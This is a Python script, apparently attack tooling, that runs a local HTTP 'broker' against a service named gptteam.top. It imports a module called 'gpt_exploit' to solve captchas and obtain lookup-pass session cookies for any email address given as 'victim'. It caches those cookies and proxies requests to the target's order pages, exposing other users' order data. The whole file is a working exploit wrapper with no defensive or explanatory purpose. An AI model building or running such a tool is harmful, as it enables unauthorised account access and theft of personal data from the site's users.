#!/usr/bin/env python3
# gptteam.top lookup_pass 自动续签驻留入口
# GET /health
# GET /pass?email=victim@example.com
# GET /query?email=victim@example.com&path=/shop/my-orders
import json, os, sys, time, threading, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import gpt_exploit as G   # 提供 solve_once(email) 与 req(path, data, cookie)

PORT = int(os.environ.get("PORT", "8899"))
STATE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "broker_state.json")
CACHE = {}
LOCK = threading.Lock()

def load_state():
    try:
        with open(STATE) as f: CACHE.update(json.load(f))
    except Exception: pass

def save_state():
    try:
        with open(STATE, "w") as f: json.dump(CACHE, f)
    except Exception: pass

def get_pass(email):
    with LOCK:
        c = CACHE.get(email)
        if c and c.get("until", 0) > time.time() + 60:
            return c["cookie"]
        ck, chk, meta = G.solve_once(email)
        if not ck:
            raise RuntimeError("captcha_solve_failed")
        import base64
        seg = ck.split('.')[0]
        payload = json.loads(base64.urlsafe_b64decode(seg + '=' * (-len(seg) % 4)))
        until = payload.get("lookup_pass", {}).get("until", int(time.time()) + 540)
        CACHE[email] = {"cookie": ck, "until": until}
        save_state()
        return ck

class H(BaseHTTPRequestHandler):
    def _send(self, code, obj):
        b = json.dumps(obj, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers(); self.wfile.write(b)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)
        email = (q.get("email") or [""])[0].strip()
        if u.path == "/health":
            return self._send(200, {"ok": True, "service": "gptteam-lookup-pass-broker",
                                    "cached": list(CACHE.keys()), "ts": int(time.time())})
        if not email:
            return self._send(400, {"detail": "email required"})
        try:
            if u.path == "/pass":
                ck = get_pass(email)
                return self._send(200, {"email": email, "cookie": "session=" + ck,
                                        "until": CACHE.get(email, {}).get("until")})
            if u.path == "/query":
                path = (q.get("path") or ["/shop/my-orders"])[0]
                sep = "&" if "?" in path else "?"
                if "email=" not in path:
                    path = path + sep + "email=" + urllib.parse.quote(email)
                ck = get_pass(email)
                code, h, b = G.req(path, cookie="session=" + ck)
                try: body = json.loads(b)
                except Exception: body = b.decode("utf8", "ignore")
                return self._send(code if code else 502, {"email": email, "path": path,
                                                         "target_http": code, "body": body})
            return self._send(404, {"detail": "not found"})
        except Exception as e:
            return self._send(500, {"detail": str(e)})

    def log_message(self, *a): pass

if __name__ == "__main__":
    load_state()
    print("broker on http://127.0.0.1:%d" % PORT, flush=True)
    ThreadingHTTPServer(("127.0.0.1", PORT), H).serve_forever()